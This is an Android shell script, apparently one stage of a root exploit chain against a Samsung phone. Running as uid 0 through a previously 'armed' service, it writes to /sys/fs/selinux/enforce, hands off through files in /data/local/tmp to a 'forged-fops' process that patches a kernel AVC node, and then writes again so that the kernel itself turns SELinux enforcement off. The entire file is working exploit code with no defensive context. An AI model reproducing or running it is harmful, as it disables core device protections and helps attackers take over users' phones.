#!/system/bin/sh
# Root side of the SELinux AVC route.  This runs as uid 0 in u:r:shell:s0
# through the armed a55 service, e.g.
#   ./a55_root_client -c "sh /data/local/tmp/gl/avc_client.sh"
#
# 1. one denied write to /sys/fs/selinux/enforce  -> creates the AVC node
# 2. ask the forged-fops process to patch that node
# 3. repeat the write -> the kernel issues the RKP cmd 0x60 itself
R=/data/local/tmp/gl
LOG=$R/avc-client.log
rm -f "$LOG" "$R/avc-request" "$R/avc-done" "$R/avc-final"
exec >>"$LOG" 2>&1
echo "avc-client start uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null) pid=$$"
echo "avc-client before=$(getenforce)"

echo 0 > /sys/fs/selinux/enforce
w1=$?
echo "avc-client write1=$w1 enforce=$(cat /sys/fs/selinux/enforce)"

echo "$$" > "$R/avc-request"
i=0
while [ ! -f "$R/avc-done" ] && [ "$i" -lt 180 ]; do
  sleep 1
  i=$((i + 1))
done
echo "avc-client waited=$i done=$(cat "$R/avc-done" 2>/dev/null)"

sleep 1
echo 0 > /sys/fs/selinux/enforce
w2=$?
e2=$(cat /sys/fs/selinux/enforce)
g2=$(getenforce)
echo "avc-client write2=$w2 enforce=$e2 getenforce=$g2"

echo "client write1=$w1 write2=$w2 enforce=$e2 getenforce=$g2 done=$(cat "$R/avc-done" 2>/dev/null)" > "$R/avc-final"
chmod 0644 "$LOG" "$R/avc-final" 2>/dev/null
exit 0
